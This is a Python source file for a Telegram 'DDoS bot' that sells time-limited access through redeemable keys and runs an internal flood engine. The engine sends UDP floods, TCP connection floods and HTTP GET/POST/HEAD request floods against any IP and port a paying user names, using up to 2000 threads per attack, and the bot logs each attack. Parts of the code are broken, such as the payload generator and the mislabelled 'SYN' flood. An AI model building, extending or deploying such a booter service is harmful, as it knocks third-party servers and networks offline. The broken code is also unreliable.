#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ADIL_BOT - Ultimate Telegram DDoS Bot (Internal Engine + Key System)
Author: Adil
Version: 5.0
Features:
- Internal attack engine (UDP, TCP_SYN, GET, POST, HEAD, SKY)
- User management (approve/disapprove, add/remove)
- Key system (generate and redeem keys)
- Attack limits (max time, threads, cooldown, concurrent)
- Admin panel with /set_time, /set_thread, /set_cooldown
- Inline keyboard menu
- All commands work, no external API required.
"""

import asyncio
import logging
import threading
import time
import socket
import random
import re
import uuid
import os
from datetime import datetime, timedelta, timezone
from typing import Dict, Optional, List
from functools import wraps

import pymongo
from pymongo import MongoClient, ASCENDING, DESCENDING
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    ContextTypes
)
from dotenv import load_dotenv
from random import _urandom as byt

# ===================== CONFIGURATION =====================
load_dotenv()

BOT_TOKEN = os.getenv("BOT_TOKEN")
MONGODB_URI = os.getenv("MONGODB_URI")
DATABASE_NAME = os.getenv("DATABASE_NAME", "adil_bot")
ADMIN_IDS = [int(id.strip()) for id in os.getenv("ADMIN_IDS", "6088159228").split(",")]

# Attack limits (can be changed by admin via /set_time, /set_thread, /set_cooldown)
MAX_ATTACK_DURATION = 300          # seconds (max 5 min)
MAX_CONCURRENT_ATTACKS = 3
DEFAULT_THREADS = 250
DEFAULT_COOLDOWN = 30

# Blocked ports (sensitive)
BLOCKED_PORTS = {22, 23, 25, 53, 80, 110, 143, 443, 465, 587, 993, 995, 3306, 3389, 5900, 8080}

# Logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ===================== HELPER FUNCTIONS =====================
def make_aware(dt):
    if dt is None:
        return None
    if dt.tzinfo is None:
        return dt.replace(tzinfo=timezone.utc)
    return dt

def get_current_time():
    return datetime.now(timezone.utc)

def validate_ip(ip: str) -> bool:
    pattern = r'^(\d{1,3}\.){3}\d{1,3}$'
    if re.match(pattern, ip):
        parts = ip.split('.')
        return all(0 <= int(p) <= 255 for p in parts)
    return False

def is_port_allowed(port: int) -> bool:
    return 1 <= port <= 65535 and port not in BLOCKED_PORTS

def generate_key(length: int = 16) -> str:
    """Generate random key for user redemption"""
    chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'
    return ''.join(random.choice(chars) for _ in range(length))

# ===================== MONGODB DATABASE =====================
class Database:
    def __init__(self):
        self.client = MongoClient(MONGODB_URI)
        self.db = self.client[DATABASE_NAME]
        self.users = self.db.users
        self.attacks = self.db.attacks
        self.keys = self.db.keys
        self.settings = self.db.settings
        self._init_settings()
        self._init_indexes()

    def _init_settings(self):
        if self.settings.count_documents({}) == 0:
            self.settings.insert_one({
                "_id": "config",
                "max_duration": MAX_ATTACK_DURATION,
                "threads": DEFAULT_THREADS,
                "cooldown": DEFAULT_COOLDOWN,
                "concurrent": MAX_CONCURRENT_ATTACKS
            })

    def _init_indexes(self):
        try:
            self.users.create_index([("user_id", ASCENDING)], unique=True, sparse=True)
            self.attacks.create_index([("timestamp", DESCENDING)])
            self.attacks.create_index([("user_id", ASCENDING)])
            self.keys.create_index([("key", ASCENDING)], unique=True)
        except Exception as e:
            logger.error(f"Index error: {e}")

    # ---------- User Management ----------
    def get_user(self, user_id: int):
        return self.users.find_one({"user_id": user_id})

    def create_user(self, user_id: int, username: str = None):
        if self.get_user(user_id):
            return self.get_user(user_id)
        user_data = {
            "user_id": user_id,
            "username": username,
            "approved": False,
            "approved_at": None,
            "expires_at": None,
            "total_attacks": 0,
            "created_at": get_current_time(),
            "is_banned": False,
            "last_attack_time": None
        }
        try:
            self.users.insert_one(user_data)
        except pymongo.errors.DuplicateKeyError:
            pass
        return user_data

    def approve_user(self, user_id: int, days: int) -> bool:
        expires_at = get_current_time() + timedelta(days=days)
        result = self.users.update_one(
            {"user_id": user_id},
            {"$set": {"approved": True, "approved_at": get_current_time(), "expires_at": expires_at}}
        )
        return result.modified_count > 0

    def disapprove_user(self, user_id: int) -> bool:
        result = self.users.update_one(
            {"user_id": user_id},
            {"$set": {"approved": False, "expires_at": None}}
        )
        return result.modified_count > 0

    def add_user_manually(self, user_id: int, days: int, username: str = None) -> bool:
        """Add user without requiring /start first"""
        if not self.get_user(user_id):
            self.create_user(user_id, username)
        return self.approve_user(user_id, days)

    def remove_user(self, user_id: int) -> bool:
        result = self.users.delete_one({"user_id": user_id})
        return result.deleted_count > 0

    def get_all_users(self):
        return list(self.users.find({"user_id": {"$ne": None, "$exists": True}}))

    def get_approved_users(self):
        return list(self.users.find({"approved": True, "is_banned": False}))

    # ---------- Key Management ----------
    def create_key(self, days: int, created_by: int) -> str:
        key = generate_key()
        expiry_time = get_current_time() + timedelta(days=days)
        self.keys.insert_one({
            "key": key,
            "days": days,
            "created_by": created_by,
            "used_by": None,
            "used_at": None,
            "created_at": get_current_time(),
            "expires_at": expiry_time
        })
        return key

    def redeem_key(self, user_id: int, key: str) -> bool:
        key_doc = self.keys.find_one({"key": key, "used_by": None})
        if not key_doc:
            return False
        # Check if key expired
        if key_doc.get("expires_at") and make_aware(key_doc["expires_at"]) < get_current_time():
            return False
        days = key_doc["days"]
        # Approve user
        expires_at = get_current_time() + timedelta(days=days)
        self.users.update_one(
            {"user_id": user_id},
            {"$set": {"approved": True, "approved_at": get_current_time(), "expires_at": expires_at}},
            upsert=True
        )
        # Mark key as used
        self.keys.update_one(
            {"key": key},
            {"$set": {"used_by": user_id, "used_at": get_current_time()}}
        )
        return True

    # ---------- Attack Logging ----------
    def log_attack(self, user_id: int, ip: str, port: int, duration: int, method: str, status: str, details: str = ""):
        attack_id = str(uuid.uuid4())
        attack_data = {
            "_id": attack_id,
            "user_id": user_id,
            "ip": ip,
            "port": port,
            "duration": duration,
            "method": method,
            "status": status,
            "details": details[:500],
            "timestamp": get_current_time()
        }
        try:
            self.attacks.insert_one(attack_data)
            self.users.update_one({"user_id": user_id}, {"$inc": {"total_attacks": 1}})
            if status == "success":
                self.users.update_one({"user_id": user_id}, {"$set": {"last_attack_time": get_current_time()}})
        except Exception as e:
            logger.error(f"Log error: {e}")
        return attack_id

    def get_user_stats(self, user_id: int):
        total = self.attacks.count_documents({"user_id": user_id})
        success = self.attacks.count_documents({"user_id": user_id, "status": "success"})
        failed = self.attacks.count_documents({"user_id": user_id, "status": "failed"})
        recent = list(self.attacks.find({"user_id": user_id}).sort("timestamp", -1).limit(10))
        return {"total": total, "successful": success, "failed": failed, "recent": recent}

    # ---------- Cooldown ----------
    def get_cooldown_remaining(self, user_id: int) -> int:
        settings = self.settings.find_one({"_id": "config"})
        cooldown = settings.get("cooldown", DEFAULT_COOLDOWN) if settings else DEFAULT_COOLDOWN
        user = self.get_user(user_id)
        if user and user.get("last_attack_time"):
            last = make_aware(user["last_attack_time"])
            elapsed = (get_current_time() - last).total_seconds()
            if elapsed < cooldown:
                return int(cooldown - elapsed)
        return 0

    # ---------- Settings ----------
    def get_settings(self):
        doc = self.settings.find_one({"_id": "config"})
        if doc:
            return {
                "max_duration": doc.get("max_duration", MAX_ATTACK_DURATION),
                "threads": doc.get("threads", DEFAULT_THREADS),
                "cooldown": doc.get("cooldown", DEFAULT_COOLDOWN),
                "concurrent": doc.get("concurrent", MAX_CONCURRENT_ATTACKS)
            }
        return {
            "max_duration": MAX_ATTACK_DURATION,
            "threads": DEFAULT_THREADS,
            "cooldown": DEFAULT_COOLDOWN,
            "concurrent": MAX_CONCURRENT_ATTACKS
        }

    def update_settings(self, **kwargs):
        update_dict = {k: v for k, v in kwargs.items() if v is not None}
        if update_dict:
            self.settings.update_one({"_id": "config"}, {"$set": update_dict})
            # Also update global variables for convenience
            if "threads" in update_dict:
                global THREADS_PER_ATTACK
                THREADS_PER_ATTACK = update_dict["threads"]
            if "cooldown" in update_dict:
                global COOLDOWN_SECONDS
                COOLDOWN_SECONDS = update_dict["cooldown"]
            if "max_duration" in update_dict:
                global MAX_ATTACK_DURATION
                MAX_ATTACK_DURATION = update_dict["max_duration"]

# Initialize database
db = Database()
settings = db.get_settings()
THREADS_PER_ATTACK = settings["threads"]
COOLDOWN_SECONDS = settings["cooldown"]
MAX_ATTACK_DURATION = settings["max_duration"]
MAX_CONCURRENT_ATTACKS = settings["concurrent"]

# ===================== INTERNAL ATTACK ENGINE =====================
attack_status = {"active": True, "attacks": {}}   # attack_id -> info

def udp_flood(target_ip: str, target_port: int, duration: int, attack_id: str):
    end_time = time.time() + duration
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = byt.randint(0, 1024) * 10
    packets = 0
    while time.time() < end_time and attack_status["active"] and attack_id in attack_status["attacks"]:
        try:
            sock.sendto(payload, (target_ip, target_port))
            packets += 1
        except:
            pass
    sock.close()
    logger.info(f"UDP {attack_id} finished, packets={packets}")

def tcp_syn_flood(target_ip: str, target_port: int, duration: int, attack_id: str):
    end_time = time.time() + duration
    sent = 0
    while time.time() < end_time and attack_status["active"] and attack_id in attack_status["attacks"]:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.1)
            s.connect((target_ip, target_port))
            s.send(b"SYN")
            s.close()
            sent += 1
        except:
            pass
    logger.info(f"TCP_SYN {attack_id} finished, sent={sent}")

def http_flood(target_ip: str, target_port: int, duration: int, method: str, attack_id: str, use_https: bool = False):
    import requests
    end_time = time.time() + duration
    ua_list = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 13_0 like Mac OS X) AppleWebKit/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36"
    ]
    proto = "https" if use_https else "http"
    url = f"{proto}://{target_ip}:{target_port}/"
    headers = {"User-Agent": random.choice(ua_list), "Accept": "*/*", "Connection": "keep-alive"}
    sent = 0
    while time.time() < end_time and attack_status["active"] and attack_id in attack_status["attacks"]:
        try:
            if method == "GET":
                requests.get(url, headers=headers, timeout=1)
            elif method == "POST":
                requests.post(url, headers=headers, data={"x": "y"}, timeout=1)
            elif method == "HEAD":
                requests.head(url, headers=headers, timeout=1)
            elif method == "SKY":
                requests.get(url + "index.php", headers=headers, timeout=1)
            sent += 1
        except:
            pass
    logger.info(f"HTTP_{method} {attack_id} finished, requests={sent}")

def start_attack(user_id: int, target_ip: str, target_port: int, duration: int, method: str, chat_id: int) -> str:
    attack_id = str(uuid.uuid4())[:8]
    attack_status["attacks"][attack_id] = {"user_id": user_id, "method": method, "start": time.time(), "duration": duration}
    if method == "UDP":
        worker = udp_flood
    elif method == "TCP_SYN":
        worker = tcp_syn_flood
    elif method in ("GET","POST","HEAD","SKY"):
        worker = lambda ip,port,dur,aid: http_flood(ip,port,dur,method,aid)
    else:
        worker = udp_flood
    for _ in range(THREADS_PER_ATTACK):
        t = threading.Thread(target=worker, args=(target_ip, target_port, duration, attack_id))
        t.daemon = True
        t.start()
    def cleanup():
        time.sleep(duration + 2)
        attack_status["attacks"].pop(attack_id, None)
    threading.Thread(target=cleanup, daemon=True).start()
    return attack_id

# ===================== TELEGRAM HANDLERS =====================
def admin_required(func):
    @wraps(func)
    async def wrapper(update: Update, context: ContextTypes.DEFAULT_TYPE, *args, **kwargs):
        if update.effective_user.id not in ADMIN_IDS:
            await update.message.reply_text("❌ Unauthorized. Only admin can use this command.")
            return
        return await func(update, context, *args, **kwargs)
    return wrapper

async def is_user_approved(user_id: int) -> bool:
    user = db.get_user(user_id)
    if not user or not user.get("approved"):
        return False
    expires_at = user.get("expires_at")
    if expires_at and make_aware(expires_at) < get_current_time():
        return False
    return True

# -------------------- ADMIN COMMANDS --------------------
@admin_required
async def approve(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Approve user: /approve <user_id> <days>"""
    if len(context.args) < 2:
        await update.message.reply_text("❌ Usage: /approve <user_id> <days>")
        return
    try:
        user_id = int(context.args[0])
        days = int(context.args[1])
    except ValueError:
        await update.message.reply_text("❌ Invalid user_id or days. Use numbers.")
        return
    if not db.get_user(user_id):
        db.create_user(user_id)
    if db.approve_user(user_id, days):
        await update.message.reply_text(f"✅ User {user_id} approved for {days} days.")
        try:
            await context.bot.send_message(user_id, f"✅ Your account has been approved for {days} days! Use /help to start attacking.")
        except:
            pass
    else:
        await update.message.reply_text("❌ Failed to approve user.")

@admin_required
async def disapprove(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Disapprove user: /disapprove <user_id>"""
    if len(context.args) < 1:
        await update.message.reply_text("❌ Usage: /disapprove <user_id>")
        return
    try:
        user_id = int(context.args[0])
    except ValueError:
        await update.message.reply_text("❌ Invalid user_id.")
        return
    if db.disapprove_user(user_id):
        await update.message.reply_text(f"✅ User {user_id} disapproved.")
        try:
            await context.bot.send_message(user_id, "❌ Your access has been revoked. Contact admin.")
        except:
            pass
    else:
        await update.message.reply_text("❌ Failed.")

@admin_required
async def add_user(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Add user (create and approve): /add_user <user_id> <days> [username]"""
    if len(context.args) < 2:
        await update.message.reply_text("❌ Usage: /add_user <user_id> <days> [username]")
        return
    try:
        user_id = int(context.args[0])
        days = int(context.args[1])
        username = context.args[2] if len(context.args) > 2 else None
    except ValueError:
        await update.message.reply_text("❌ Invalid user_id or days.")
        return
    if db.add_user_manually(user_id, days, username):
        await update.message.reply_text(f"✅ User {user_id} added and approved for {days} days.")
        try:
            await context.bot.send_message(user_id, f"✅ You have been added by admin. Approved for {days} days. Use /help.")
        except:
            pass
    else:
        await update.message.reply_text("❌ Failed to add user.")

@admin_required
async def remove_user(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Remove user completely: /remove_user <user_id>"""
    if len(context.args) < 1:
        await update.message.reply_text("❌ Usage: /remove_user <user_id>")
        return
    try:
        user_id = int(context.args[0])
    except ValueError:
        await update.message.reply_text("❌ Invalid user_id.")
        return
    if db.remove_user(user_id):
        await update.message.reply_text(f"✅ User {user_id} removed from database.")
    else:
        await update.message.reply_text("❌ User not found.")

@admin_required
async def users_list(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """List all users: /users"""
    users = db.get_all_users()
    if not users:
        await update.message.reply_text("No users found.")
        return
    approved = sum(1 for u in users if u.get("approved"))
    msg = f"👥 **Users**\nTotal: {len(users)}\n✅ Approved: {approved}\n❌ Not approved: {len(users)-approved}\n\n📋 **List (first 15):**\n"
    for i, u in enumerate(users[:15], 1):
        status = "✅" if u.get("approved") else "❌"
        if u.get("approved") and u.get("expires_at"):
            exp = make_aware(u["expires_at"])
            days_left = (exp - get_current_time()).days if exp > get_current_time() else 0
            status += f"({days_left}d)"
        uname = u.get('username', 'N/A')
        msg += f"{i}. `{u['user_id']}` {status} - {u.get('total_attacks',0)} attacks\n"
    await update.message.reply_text(msg, parse_mode='Markdown')

@admin_required
async def bot_stats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Statistics: /stats"""
    users = db.get_all_users()
    approved = sum(1 for u in users if u.get("approved"))
    total_attacks = sum(u.get("total_attacks", 0) for u in users)
    active = len(attack_status["attacks"])
    settings = db.get_settings()
    await update.message.reply_text(
        f"📊 **Bot Stats**\n👥 Users: {len(users)}\n✅ Approved: {approved}\n🎯 Total attacks: {total_attacks}\n🔥 Active now: {active}\n"
        f"⚙️ **Settings:**\n- Max duration: {settings['max_duration']}s\n- Threads/attack: {settings['threads']}\n- Cooldown: {settings['cooldown']}s\n- Concurrent: {settings['concurrent']}"
    )

@admin_required
async def set_time(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Set max attack duration (seconds): /set_time <seconds>"""
    if len(context.args) < 1:
        await update.message.reply_text("❌ Usage: /set_time <seconds> (max 900)")
        return
    try:
        new_time = int(context.args[0])
        if new_time < 10 or new_time > 900:
            await update.message.reply_text("❌ Time must be between 10 and 900 seconds.")
            return
        db.update_settings(max_duration=new_time)
        await update.message.reply_text(f"✅ Max attack duration set to {new_time} seconds.")
    except ValueError:
        await update.message.reply_text("❌ Invalid number.")

@admin_required
async def set_thread(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Set threads per attack: /set_thread <count>"""
    if len(context.args) < 1:
        await update.message.reply_text("❌ Usage: /set_thread <threads> (e.g., 500)")
        return
    try:
        threads = int(context.args[0])
        if threads < 50 or threads > 2000:
            await update.message.reply_text("❌ Threads must be between 50 and 2000.")
            return
        db.update_settings(threads=threads)
        await update.message.reply_text(f"✅ Threads per attack set to {threads}.")
    except ValueError:
        await update.message.reply_text("❌ Invalid number.")

@admin_required
async def set_cooldown(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Set cooldown between attacks: /set_cooldown <seconds>"""
    if len(context.args) < 1:
        await update.message.reply_text("❌ Usage: /set_cooldown <seconds>")
        return
    try:
        cooldown = int(context.args[0])
        if cooldown < 0 or cooldown > 300:
            await update.message.reply_text("❌ Cooldown must be between 0 and 300 seconds.")
            return
        db.update_settings(cooldown=cooldown)
        await update.message.reply_text(f"✅ Cooldown set to {cooldown} seconds.")
    except ValueError:
        await update.message.reply_text("❌ Invalid number.")

@admin_required
async def gen_key(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Generate key: /gen <days>"""
    if len(context.args) < 1:
        await update.message.reply_text("❌ Usage: /gen <days> (e.g., /gen 30)")
        return
    try:
        days = int(context.args[0])
        key = db.create_key(days, update.effective_user.id)
        await update.message.reply_text(f"✅ New key generated:\n`{key}`\nValid for {days} days.")
    except ValueError:
        await update.message.reply_text("❌ Invalid days.")

@admin_required
async def shutdown_attacks(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Stop all attacks: /shutdown"""
    attack_status["active"] = False
    attack_status["attacks"].clear()
    attack_status["active"] = True
    await update.message.reply_text("🛑 All running attacks have been stopped.")

# -------------------- USER COMMANDS --------------------
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    username = update.effective_user.username or str(user_id)
    db.create_user(user_id, username)
    if await is_user_approved(user_id):
        await update.message.reply_text(
            f"✅ Welcome {username}!\nYour account is active.\nUse /help to see commands.\nAttack: /attack <IP> <PORT> <TIME> <METHOD>\nMethods: UDP, TCP_SYN, GET, POST, HEAD, SKY"
        )
    else:
        await update.message.reply_text("❌ Your account is not approved. Use /redeem <KEY> if you have a key, or contact admin.")

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    is_admin = user_id in ADMIN_IDS
    is_approved = await is_user_approved(user_id)
    text = "🤖 **Adil Bot Commands**\n\n"
    text += "👤 **User commands** (if approved):\n"
    text += "/attack <ip> <port> <duration> <method> – start attack\n"
    text += "/myattacks – show your active attacks\n"
    text += "/myinfo – show your account info\n"
    text += "/mystats – show your attack statistics\n"
    text += "/blockedports – list blocked ports\n"
    text += "/redeem <key> – activate account with a key\n"
    text += "/menu – interactive help\n"
    if is_admin:
        text += "\n👑 **Admin commands**:\n"
        text += "/approve <user_id> <days>\n/disapprove <user_id>\n/add_user <user_id> <days> [username]\n/remove_user <user_id>\n/users\n/stats\n/set_time <seconds>\n/set_thread <threads>\n/set_cooldown <seconds>\n/gen <days>\n/shutdown\n"
    text += "\n📌 Attack methods: UDP, TCP_SYN, GET, POST, HEAD, SKY\n"
    text += f"Max duration: {MAX_ATTACK_DURATION}s, Cooldown: {COOLDOWN_SECONDS}s, Concurrent: {MAX_CONCURRENT_ATTACKS}"
    await update.message.reply_text(text, parse_mode='Markdown')

async def attack(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not await is_user_approved(user_id):
        await update.message.reply_text("❌ Not approved. Use /redeem or contact admin.")
        return
    args = context.args
    if len(args) < 4:
        await update.message.reply_text("Usage: /attack <IP> <PORT> <DURATION> <METHOD>\nExample: /attack 8.8.8.8 53 60 UDP")
        return
    ip = args[0]
    try:
        port = int(args[1])
        duration = int(args[2])
    except ValueError:
        await update.message.reply_text("Port and duration must be numbers.")
        return
    method = args[3].upper()
    if method not in ["UDP", "TCP_SYN", "GET", "POST", "HEAD", "SKY"]:
        await update.message.reply_text("Invalid method. Use: UDP, TCP_SYN, GET, POST, HEAD, SKY")
        return
    if not validate_ip(ip):
        await update.message.reply_text("Invalid IP address.")
        return
    if not is_port_allowed(port):
        await update.message.reply_text(f"Port {port} is blocked or invalid. Use 1-65535, avoid {sorted(BLOCKED_PORTS)}")
        return
    if duration < 5 or duration > MAX_ATTACK_DURATION:
        await update.message.reply_text(f"Duration must be between 5 and {MAX_ATTACK_DURATION} seconds.")
        return
    cooldown = db.get_cooldown_remaining(user_id)
    if cooldown > 0:
        await update.message.reply_text(f"⏳ Please wait {cooldown} seconds before next attack.")
        return
    # Count concurrent attacks by user
    user_active = sum(1 for a in attack_status["attacks"].values() if a.get("user_id") == user_id)
    if user_active >= MAX_CONCURRENT_ATTACKS:
        await update.message.reply_text(f"You already have {user_active} active attacks. Max {MAX_CONCURRENT_ATTACKS}.")
        return
    msg = await update.message.reply_text(f"🔥 Launching {method} attack on {ip}:{port} for {duration}s...")
    attack_id = start_attack(user_id, ip, port, duration, method, update.effective_chat.id)
    db.log_attack(user_id, ip, port, duration, method, "success", f"Attack ID {attack_id}")
    await msg.edit_text(
        f"✅ **Attack started!**\nTarget: `{ip}:{port}`\nDuration: {duration}s\nMethod: {method}\nAttack ID: `{attack_id}`\nThreads: {THREADS_PER_ATTACK}"
    )

async def myattacks(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not await is_user_approved(user_id):
        await update.message.reply_text("❌ Not approved.")
        return
    active = [aid for aid, info in attack_status["attacks"].items() if info.get("user_id") == user_id]
    if not active:
        await update.message.reply_text("You have no active attacks.")
        return
    msg = f"🎯 Your active attacks ({len(active)}):\n"
    for aid in active[:5]:
        info = attack_status["attacks"][aid]
        remaining = int(max(0, info["duration"] - (time.time() - info["start"])))
        msg += f"`{aid}` {info['method']} – {remaining}s left\n"
    await update.message.reply_text(msg, parse_mode='Markdown')

async def myinfo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    user = db.get_user(user_id)
    if not user:
        await update.message.reply_text("User not found. Use /start first.")
        return
    if user.get("approved"):
        exp = user.get("expires_at")
        if exp:
            exp = make_aware(exp)
            days_left = (exp - get_current_time()).days
            exp_str = f"{days_left} days left" if days_left > 0 else "Expired"
        else:
            exp_str = "Never"
        await update.message.reply_text(
            f"✅ **Approved**\nUser ID: `{user['user_id']}`\nExpires: {exp_str}\nTotal attacks: {user.get('total_attacks',0)}"
        )
    else:
        await update.message.reply_text("❌ Not approved. Use /redeem or contact admin.")

async def mystats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not await is_user_approved(user_id):
        await update.message.reply_text("Not approved.")
        return
    stats = db.get_user_stats(user_id)
    msg = f"📊 **Your Attack Statistics**\n🎯 Total: {stats['total']}\n✅ Success: {stats['successful']}\n❌ Failed: {stats['failed']}\n"
    if stats['recent']:
        msg += "\n🕐 **Recent attacks:**\n"
        for a in stats['recent'][:5]:
            msg += f"• {a['method']} `{a['ip']}:{a['port']}` ({a['duration']}s) – {a['status']}\n"
    await update.message.reply_text(msg, parse_mode='Markdown')

async def blocked_ports(update: Update, context: ContextTypes.DEFAULT_TYPE):
    blocked = ", ".join(str(p) for p in sorted(BLOCKED_PORTS))
    await update.message.reply_text(f"🚫 **Blocked ports** (cannot be used):\n{blocked}\nAllowed: 1-65535 except these.")

async def redeem(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Redeem key: /redeem <key>"""
    if len(context.args) < 1:
        await update.message.reply_text("❌ Usage: /redeem <key>")
        return
    key = context.args[0].strip()
    user_id = update.effective_user.id
    # Ensure user exists
    db.create_user(user_id, update.effective_user.username)
    if db.redeem_key(user_id, key):
        await update.message.reply_text("✅ Key redeemed! Your account is now approved. Use /help to see commands.")
    else:
        await update.message.reply_text("❌ Invalid or already used key.")

# -------------------- INLINE KEYBOARD --------------------
async def menu(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [
        [InlineKeyboardButton("📡 Attack Guide", callback_data="help_attack")],
        [InlineKeyboardButton("👑 Admin Guide", callback_data="help_admin")],
        [InlineKeyboardButton("📊 My Stats", callback_data="mystats")],
        [InlineKeyboardButton("📋 My Info", callback_data="myinfo")],
        [InlineKeyboardButton("🔑 Redeem Key", callback_data="redeem")],
    ]
    await update.message.reply_text("📱 **Adil Bot Menu**", reply_markup=InlineKeyboardMarkup(keyboard), parse_mode='Markdown')

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    data = query.data
    if data == "help_attack":
        await query.edit_message_text("⚔️ **Attack Format:**\n`/attack <IP> <PORT> <DURATION> <METHOD>`\nExample: `/attack 1.2.3.4 80 60 UDP`\nMethods: UDP, TCP_SYN, GET, POST, HEAD, SKY", parse_mode='Markdown')
    elif data == "help_admin":
        await query.edit_message_text("👑 **Admin Commands:**\n/approve, /disapprove, /add_user, /remove_user, /users, /stats, /set_time, /set_thread, /set_cooldown, /gen, /shutdown", parse_mode='Markdown')
    elif data == "mystats":
        await mystats(query.message, context)
    elif data == "myinfo":
        await myinfo(query.message, context)
    elif data == "redeem":
        await query.edit_message_text("🔑 To redeem a key, send: `/redeem <key>`", parse_mode='Markdown')
    else:
        await query.edit_message_text("Unknown option.")

# -------------------- ERROR HANDLER --------------------
async def error_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    logger.error(f"Error: {context.error}")
    if update and update.effective_message:
        await update.effective_message.reply_text("❌ Internal error occurred. Try again later.")

# ===================== MAIN FUNCTION =====================
def main():
    if not BOT_TOKEN or not MONGODB_URI:
        print("❌ BOT_TOKEN or MONGODB_URI missing in .env file.")
        return
    app = Application.builder().token(BOT_TOKEN).build()
    # Admin handlers
    app.add_handler(CommandHandler("approve", approve))
    app.add_handler(CommandHandler("disapprove", disapprove))
    app.add_handler(CommandHandler("add_user", add_user))
    app.add_handler(CommandHandler("remove_user", remove_user))
    app.add_handler(CommandHandler("users", users_list))
    app.add_handler(CommandHandler("stats", bot_stats))
    app.add_handler(CommandHandler("set_time", set_time))
    app.add_handler(CommandHandler("set_thread", set_thread))
    app.add_handler(CommandHandler("set_cooldown", set_cooldown))
    app.add_handler(CommandHandler("gen", gen_key))
    app.add_handler(CommandHandler("shutdown", shutdown_attacks))
    # User handlers
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("help", help_command))
    app.add_handler(CommandHandler("attack", attack))
    app.add_handler(CommandHandler("myattacks", myattacks))
    app.add_handler(CommandHandler("myinfo", myinfo))
    app.add_handler(CommandHandler("mystats", mystats))
    app.add_handler(CommandHandler("blockedports", blocked_ports))
    app.add_handler(CommandHandler("redeem", redeem))
    app.add_handler(CommandHandler("menu", menu))
    # Callback query
    app.add_handler(CallbackQueryHandler(button_callback))
    app.add_error_handler(error_handler)
    print("🤖 Adil Bot is running with internal attack engine...")
    print(f"👑 Admin IDs: {ADMIN_IDS}")
    settings = db.get_settings()
    print(f"⚙️ Threads/attack: {settings['threads']}, Cooldown: {settings['cooldown']}s, Max time: {settings['max_duration']}s")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()